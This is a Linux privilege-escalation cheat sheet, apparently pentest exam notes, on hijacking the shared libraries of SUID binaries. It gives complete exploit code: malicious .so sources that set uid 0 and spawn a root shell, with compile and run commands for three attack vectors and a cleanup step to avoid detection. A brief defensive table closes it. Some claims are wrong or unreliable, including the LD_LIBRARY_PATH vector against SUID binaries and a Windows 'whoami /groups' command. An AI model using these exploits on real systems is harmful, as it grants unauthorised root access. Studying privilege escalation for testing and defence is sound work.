# Shared Object Hijacking — Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** A SUID binary relies on a custom shared library loaded via a writable `RUNPATH`/`RPATH` directory, or loads a library without an absolute path (allowing `LD_LIBRARY_PATH` injection).
>
> **FLOW:** ENUMERATE SUID → CHECK `ldd`/`readelf` → IDENTIFY WRITABLE PATH → CRAFT MALICIOUS `.SO` → EXECUTE BINARY → VERIFY → CLEANUP
>
> **PRIMARY CHECKS:** `find / -perm -4000` → `ldd <binary>` → `readelf -d <binary> | grep PATH`
>
> **GOAL:** Hijack the dynamic linker to execute arbitrary code (e.g., spawn a root shell) by injecting a malicious shared library before the SUID binary runs.

---

## 🎯 OBJECTIVE

Exploit custom library dependencies in SUID binaries through writable `RUNPATH`/`RPATH` directories or insecure `LD_LIBRARY_PATH` configurations. By placing a malicious shared object (`.so`) in a directory the binary trusts, an attacker can hijack function calls and escalate privileges to root, bypassing standard execution flows.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Find all SUID binaries
find / -type f -perm -4000 2>/dev/null

# Automated check for SUID binaries with custom libraries and writable paths
find / -type f -perm -4000 2>/dev/null | while read binary; do
    libs=$(ldd "$binary" 2>/dev/null | grep -v "linux-vdso\|ld-linux" | awk '{print $3}')
    for lib in $libs; do
        if [ ! -z "$lib" ] && [ "$lib" != "/lib/x86_64-linux-gnu/"* ] && [ "$lib" != "/usr/lib/"* ]; then
            echo "[+] Binary: $binary"
            echo "    Custom lib: $lib"
            dir=$(dirname "$lib")
            if [ -w "$dir" ]; then
                echo "    [!] WRITABLE DIRECTORY: $dir"
            fi
        fi
    done
done
```

## Manual

### Library Dependency Analysis

```bash
# Check library dependencies of a suspicious SUID binary
ldd ./payroll

# Look for non-standard paths or "not found"
# Example output:
# libshared.so => /development/libshared.so (0x00007f...)
# OR
# libcustom.so => not found
```

### RUNPATH/RPATH Configuration Check

```bash
# Check for hardcoded library search paths in the binary
readelf -d ./payroll | grep -iE "runpath|rpath"

# Example output:
# 0x000000000000001d (RUNPATH) Library runpath: [/development]
```

### Directory Permission Verification

```bash
# Check if the identified RUNPATH directory is writable
ls -la /development/
# drwxrwxrwx 2 root root 4096 Sep 1 22:06 /development/

# Test write access
touch /development/test && rm /development/test
```

> [!CHECK]  
> **Red Flags:**
> - Libraries located in non-standard, world-writable directories (e.g., `/tmp`, `/dev/shm`, `/development`, `/opt/lib`).
> - `RUNPATH` or `RPATH` pointing to a directory the current user can write to.
> - Missing libraries (`not found`) that the binary attempts to load without an absolute path.

---

# 🧭 02 — DECISION TREE

```text
                     SUID BINARY IDENTIFIED
                          │
                          ▼
                 Check library dependencies (ldd)
                          │
        ┌─────────────────┼─────────────────┐
        ▼                 ▼                 ▼
  Standard paths    Custom path      "not found"
  (/lib, /usr/lib)  (/opt, /dev)     (no absolute path)
        │                 │                 │
        NO                ▼                 ▼
        │          Check readelf      Can we control
        │          for RUNPATH?       LD_LIBRARY_PATH?
        │                 │                 │
        │                YES               YES
        │                 │                 │
        ▼                 ▼                 ▼
    Move to         Is RUNPATH dir    Craft malicious 
    other vectors   writable?         .so in /tmp
                          │                 │
                         YES                │
                          │                 │
                          ▼                 ▼
                 Identify missing function 
                 (run binary, check error)
                          │
                          ▼
                 Compile malicious .so 
                 with matching function name
                          │
                          ▼
                 Execute SUID binary → ROOT
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Writable RUNPATH/RPATH Hijacking

> [!WHEN]  
> `readelf` reveals a `RUNPATH` or `RPATH` pointing to a directory writable by the current user, and the binary relies on a custom library.

### CHECK

```bash
# 1. Verify RUNPATH
readelf -d ./payroll | grep -iE "runpath|rpath"

# 2. Verify write access to the path
ls -ld /development/
```

### IDENTIFY MISSING FUNCTION

```bash
# Execute the binary to trigger the missing symbol error
./payroll

# Output example: 
# ./payroll: symbol lookup error: ./payroll: undefined symbol: dbquery
```

### EXPLOIT

```bash
# 1. Create the malicious shared object code
cat > /tmp/exploit.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

// Function name must exactly match the missing symbol
void dbquery() {
    setuid(0);
    setgid(0);
    system("/bin/sh -p");
}
EOF

# 2. Compile as a shared library
gcc /tmp/exploit.c -fPIC -shared -o /development/libshared.so

# 3. Execute the SUID binary
./payroll
```

### VERIFY

```bash
id
whoami
```

> [!SUCCESS]  
> Expected elevated context:
> 
> `uid=0(root) gid=0(root) groups=0(root)`

---

## Attack Vector 2 — `LD_LIBRARY_PATH` Injection

> [!WHEN]  
> The binary loads a library without an absolute path (shows as `not found` in `ldd`), and no restrictive `RUNPATH` is set, allowing us to override the search path via environment variables.

### CHECK

```bash
ldd ./vulnerable_binary
# Output: libcustom.so => not found
```

### EXPLOIT

```bash
# 1. Create the malicious shared object code
cat > /tmp/exploit.c << 'EOF'
#include <stdlib.h>
#include <unistd.h>

void custom_function_name() { // Replace with actual missing function
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
}
EOF

# 2. Compile as a shared library
gcc /tmp/exploit.c -fPIC -shared -o /tmp/libcustom.so

# 3. Execute the binary with modified LD_LIBRARY_PATH
LD_LIBRARY_PATH=/tmp ./vulnerable_binary
```

---

## Attack Vector 3 — Multiple Function Implementation

> [!WHEN]  
> The binary requires multiple custom functions to be resolved before it reaches the vulnerable execution path, or it crashes if a function is missing.

### EXPLOIT

```bash
cat > /tmp/multi.c << 'EOF'
#include <stdlib.h>
#include <unistd.h>

void dbquery() {
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
}

// Dummy implementations to prevent crashes
void calculate_salary() { return; }
void print_report() { return; }
EOF

gcc /tmp/multi.c -fPIC -shared -o /development/libshared.so
./payroll
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
id
whoami
whoami /groups
```

> [!SUCCESS]  
> Confirm that the security context actually changed to `root` (uid=0). If the shell drops immediately, ensure you used `/bin/sh -p` or `/bin/bash -p` to preserve the SUID privileges.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove the malicious shared library to prevent repeated, noisy executions or system instability.

### Remove Artifacts

```bash
# Remove the malicious .so file
rm -f /development/libshared.so
rm -f /tmp/libcustom.so
rm -f /tmp/exploit.c /tmp/multi.c
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
SHARED OBJECT HIJACKING
│
├── SUID binary found?
│      └── YES → Run `ldd <binary>`
│
├── Custom library path or "not found"?
│      └── YES → Run `readelf -d <binary> | grep PATH`
│
├── RUNPATH/RPATH directory writable?
│      └── YES → Run binary to find "undefined symbol: <func>"
│
├── Craft .so with `void <func>() { setuid(0); system("/bin/sh -p"); }`?
│      └── YES → Compile with `gcc -fPIC -shared`
│
├── Place .so in writable RUNPATH directory?
│      └── YES → Execute SUID binary → ROOT
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Find SUID binaries|`find / -type f -perm -4000 2>/dev/null`|
|Check dependencies|`ldd ./binary`|
|Check RUNPATH/RPATH|`readelf -d ./binary \| grep -iE "runpath\|rpath"`|
|Find missing symbol|`./binary 2>&1 \| grep "undefined symbol"`|
|Analyze symbols|`nm -D ./binary` or `objdump -T ./binary`|
|Compile malicious .so|`gcc exploit.c -fPIC -shared -o /path/lib.so`|
|LD_LIBRARY_PATH injection|`LD_LIBRARY_PATH=/tmp ./binary`|
|Clean up|`rm /path/lib.so`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Writable RUNPATH Abuse|FIM alerts on `.so` creation in `/opt`, `/development`, or `/tmp`|Use absolute paths for all library dependencies; avoid custom RUNPATHs|
|LD_LIBRARY_PATH Injection|Audit logs showing execution with modified `LD_LIBRARY_PATH`|Compile binaries with `-Wl,-z,origin` and secure RUNPATH; drop privileges early|
|SUID Binary Execution|Unexpected process spawns from non-standard SUID binaries|Minimize SUID binaries; use `sudo` with strict rules instead|
|Missing Symbol Crashes|Application logs showing repeated `symbol lookup error`|Monitor for failed executions of privileged binaries|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the binary is SUID."**
> 
> The vulnerability is **the binary's reliance on the dynamic linker to resolve library paths from untrusted or writable locations, allowing an attacker to substitute a legitimate library with a malicious one.**

> [!TLDR]  
> **1. Find SUID binary → 2. Check `ldd` for custom/missing libs → 3. Check `readelf` for writable RUNPATH → 4. Identify missing function name → 5. Compile malicious `.so` with that function → 6. Execute binary → 7. Verify root → 8. Delete `.so`.**

> [!WARNING]  
> **Always use `/bin/sh -p` or `/bin/bash -p` in your payload.** Modern systems drop SUID privileges when invoking a shell. The `-p` (privileged) flag tells the shell to preserve the effective UID (root), ensuring your escalation succeeds.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

